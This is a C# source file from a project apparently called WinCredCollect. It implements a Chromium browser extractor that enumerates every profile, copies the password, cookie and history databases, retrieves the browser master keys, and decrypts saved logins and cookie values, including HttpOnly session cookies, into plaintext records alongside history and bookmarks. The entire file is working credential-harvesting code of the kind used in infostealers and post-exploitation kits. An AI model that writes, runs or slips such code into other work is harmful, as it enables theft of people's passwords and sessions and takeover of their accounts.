using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using System.Text;
using WinCredCollect.Core;
using WinCredCollect.Crypto;
using WinCredCollect.IO;

namespace WinCredCollect.Browser.Chromium
{
    public sealed class ChromiumBrowserExtractor : IExtractor
    {
        private readonly BrowserConfig _cfg;
        private readonly HashSet<string> _categories;

        public ChromiumBrowserExtractor(BrowserConfig cfg, IEnumerable<string> categories = null)
        {
            _cfg = cfg;
            _categories = categories != null
                ? new HashSet<string>(categories, StringComparer.OrdinalIgnoreCase)
                : new HashSet<string>(new[] { "password", "cookie", "bookmark", "history" }, StringComparer.OrdinalIgnoreCase);
        }

        public string Name => "browser:" + _cfg.Key;

        public bool CanRun()
        {
            var dir = BrowserRegistry.ResolvePath(_cfg.UserDataDir) ?? _cfg.UserDataDir;
            return Directory.Exists(dir);
        }

        public ExtractResult Extract()
        {
            var userData = BrowserRegistry.ResolvePath(_cfg.UserDataDir) ?? _cfg.UserDataDir;
            if (!Directory.Exists(userData))
                return ExtractResult.Fail(Name, "user data dir missing");

            var items = new List<object>();
            var counts = new Dictionary<string, int>(StringComparer.OrdinalIgnoreCase);
            string session = Path.Combine(Path.GetTempPath(), "wcc_" + Guid.NewGuid().ToString("N"));
            Directory.CreateDirectory(session);

            try
            {
                var keys = ChromiumMasterKey.Retrieve(userData, _cfg);
                foreach (var profileDir in DiscoverProfiles(userData))
                {
                    string profileName = Path.GetFileName(profileDir);
                    if (_categories.Contains("password"))
                        TryExtract(profileName, "password", counts, items,
                            () => ExtractPasswords(profileDir, profileName, keys, session).Cast<object>());
                    if (_categories.Contains("cookie"))
                        TryExtract(profileName, "cookie", counts, items,
                            () => ExtractCookies(profileDir, profileName, keys, session).Cast<object>());
                    if (_categories.Contains("history"))
                        TryExtract(profileName, "history", counts, items,
                            () => ExtractHistory(profileDir, profileName, session).Cast<object>());
                    if (_categories.Contains("bookmark"))
                        TryExtract(profileName, "bookmark", counts, items,
                            () => ExtractBookmarks(profileDir, profileName).Cast<object>());
                }
                return ExtractResult.Ok(Name, items, counts);
            }
            catch (Exception ex)
            {
                return ExtractResult.Fail(Name, ex.Message);
            }
            finally
            {
                try { Directory.Delete(session, true); }
                catch (Exception ex) { Log.Debug("failed to clean temp dir {0}: {1}", session, ex.Message); }
            }
        }

        private void TryExtract(string profile, string category, Dictionary<string, int> counts, List<object> items, Func<IEnumerable<object>> extract)
        {
            try
            {
                var rows = extract().ToList();
                counts[category] = counts.ContainsKey(category) ? counts[category] + rows.Count : rows.Count;
                items.AddRange(rows);
            }
            catch (Exception ex)
            {
                Log.Warn("[{0}] {1}/{2}: {3}", Name, profile, category, ex.Message);
            }
        }

        private static IEnumerable<string> DiscoverProfiles(string userData)
        {
            var list = new List<string>();
            // Default
            if (File.Exists(Path.Combine(userData, "Preferences")) ||
                File.Exists(Path.Combine(userData, "Login Data")) ||
                Directory.Exists(Path.Combine(userData, "Default")))
            {
                var def = Path.Combine(userData, "Default");
                if (Directory.Exists(def)) list.Add(def);
                else if (File.Exists(Path.Combine(userData, "Login Data"))) list.Add(userData); // Opera flat
            }

            try
            {
                foreach (var dir in Directory.GetDirectories(userData))
                {
                    var name = Path.GetFileName(dir);
                    if (string.Equals(name, "Default", StringComparison.OrdinalIgnoreCase)) continue;
                    if (string.Equals(name, "System Profile", StringComparison.OrdinalIgnoreCase)) continue;
                    if (string.Equals(name, "Guest Profile", StringComparison.OrdinalIgnoreCase)) continue;
                    if (File.Exists(Path.Combine(dir, "Preferences")) || File.Exists(Path.Combine(dir, "Login Data")))
                        list.Add(dir);
                }
            }
            catch { /* ignore */ }

            if (list.Count == 0 && Directory.Exists(userData))
                list.Add(userData);
            return list.Distinct(StringComparer.OrdinalIgnoreCase);
        }

        private List<LoginEntry> ExtractPasswords(string profileDir, string profileName, MasterKeys keys, string session)
        {
            var src = Path.Combine(profileDir, "Login Data");
            var copy = FileCopy.CopyToTemp(src, session);
            if (copy == null) return new List<LoginEntry>();

            return SqliteHelper.Query(copy,
                "SELECT origin_url, username_value, password_value, date_created FROM logins",
                r =>
                {
                    var pwdBytes = SqliteHelper.GetBytes(r, 2);
                    var plain = ChromiumCipher.Decrypt(keys.V10, keys.V20, pwdBytes);
                    return new LoginEntry
                    {
                        Browser = _cfg.Name,
                        Profile = profileName,
                        Url = r.IsDBNull(0) ? "" : r.GetString(0),
                        Username = r.IsDBNull(1) ? "" : r.GetString(1),
                        Password = plain == null ? "" : System.Text.Encoding.UTF8.GetString(plain),
                        CreatedAt = ChromiumTime(r.IsDBNull(3) ? 0 : Convert.ToInt64(r.GetValue(3)))
                    };
                });
        }

        private List<CookieEntry> ExtractCookies(string profileDir, string profileName, MasterKeys keys, string session)
        {
            string src = Path.Combine(profileDir, "Network", "Cookies");
            if (!File.Exists(src)) src = Path.Combine(profileDir, "Cookies");
            var copy = FileCopy.CopyToTemp(src, session);
            if (copy == null) return new List<CookieEntry>();
            string dbPath = copy;

            return SqliteHelper.Query(dbPath,
                "SELECT host_key, name, path, encrypted_value, expires_utc, is_secure, is_httponly FROM cookies",
                r =>
                {
                    var enc = SqliteHelper.GetBytes(r, 3);
                    var plain = ChromiumCipher.Decrypt(keys.V10, keys.V20, enc);
                    // Some rows store plaintext in older schemas
                    string value;
                    if (plain != null) value = Encoding.UTF8.GetString(plain);
                    else if (enc != null && enc.Length > 0 && enc[0] >= 0x20 && enc[0] < 0x7f)
                        value = Encoding.UTF8.GetString(enc);
                    else value = "";
                    return new CookieEntry
                    {
                        Browser = _cfg.Name,
                        Profile = profileName,
                        Host = r.IsDBNull(0) ? "" : r.GetString(0),
                        Name = r.IsDBNull(1) ? "" : r.GetString(1),
                        Path = r.IsDBNull(2) ? "" : r.GetString(2),
                        Value = value,
                        ExpireAt = ChromiumTime(r.IsDBNull(4) ? 0 : Convert.ToInt64(r.GetValue(4))),
                        IsSecure = !r.IsDBNull(5) && Convert.ToInt32(r.GetValue(5)) != 0,
                        IsHttpOnly = !r.IsDBNull(6) && Convert.ToInt32(r.GetValue(6)) != 0
                    };
                });
        }

        private List<HistoryEntry> ExtractHistory(string profileDir, string profileName, string session)
        {
            var src = Path.Combine(profileDir, "History");
            var copy = FileCopy.CopyToTemp(src, session);
            if (copy == null) return new List<HistoryEntry>();

            return SqliteHelper.Query(copy,
                "SELECT url, title, visit_count, last_visit_time FROM urls ORDER BY last_visit_time DESC LIMIT 5000",
                r => new HistoryEntry
                {
                    Browser = _cfg.Name,
                    Profile = profileName,
                    Url = r.IsDBNull(0) ? "" : r.GetString(0),
                    Title = r.IsDBNull(1) ? "" : r.GetString(1),
                    VisitCount = r.IsDBNull(2) ? 0 : Convert.ToInt64(r.GetValue(2)),
                    LastVisit = ChromiumTime(r.IsDBNull(3) ? 0 : Convert.ToInt64(r.GetValue(3)))
                });
        }

        private List<BookmarkEntry> ExtractBookmarks(string profileDir, string profileName)
        {
            var path = Path.Combine(profileDir, "Bookmarks");
            var list = new List<BookmarkEntry>();
            if (!File.Exists(path)) return list;
            try
            {
                var root = SimpleJson.ParseObject(File.ReadAllText(path));
                var roots = SimpleJson.GetObject(root, "roots");
                if (roots == null) return list;
                foreach (var key in roots.Keys)
                    WalkBookmarks(roots[key] as Dictionary<string, object>, key, profileName, list);
            }
            catch { /* ignore */ }
            return list;
        }

        private void WalkBookmarks(Dictionary<string, object> node, string folder, string profileName, List<BookmarkEntry> list)
        {
            if (node == null) return;
            var type = SimpleJson.GetString(node, "type");
            if (string.Equals(type, "url", StringComparison.OrdinalIgnoreCase))
            {
                list.Add(new BookmarkEntry
                {
                    Browser = _cfg.Name,
                    Profile = profileName,
                    Name = SimpleJson.GetString(node, "name") ?? "",
                    Url = SimpleJson.GetString(node, "url") ?? "",
                    Folder = folder
                });
                return;
            }
            var children = SimpleJson.GetArray(node, "children");
            if (children == null) return;
            var name = SimpleJson.GetString(node, "name") ?? folder;
            foreach (var c in children)
                WalkBookmarks(c as Dictionary<string, object>, name, profileName, list);
        }

        private static DateTime? ChromiumTime(long v)
        {
            if (v <= 0) return null;
            try
            {
                // microseconds since 1601-01-01
                return DateTime.FromFileTimeUtc(v * 10);
            }
            catch { return null; }
        }
    }
}
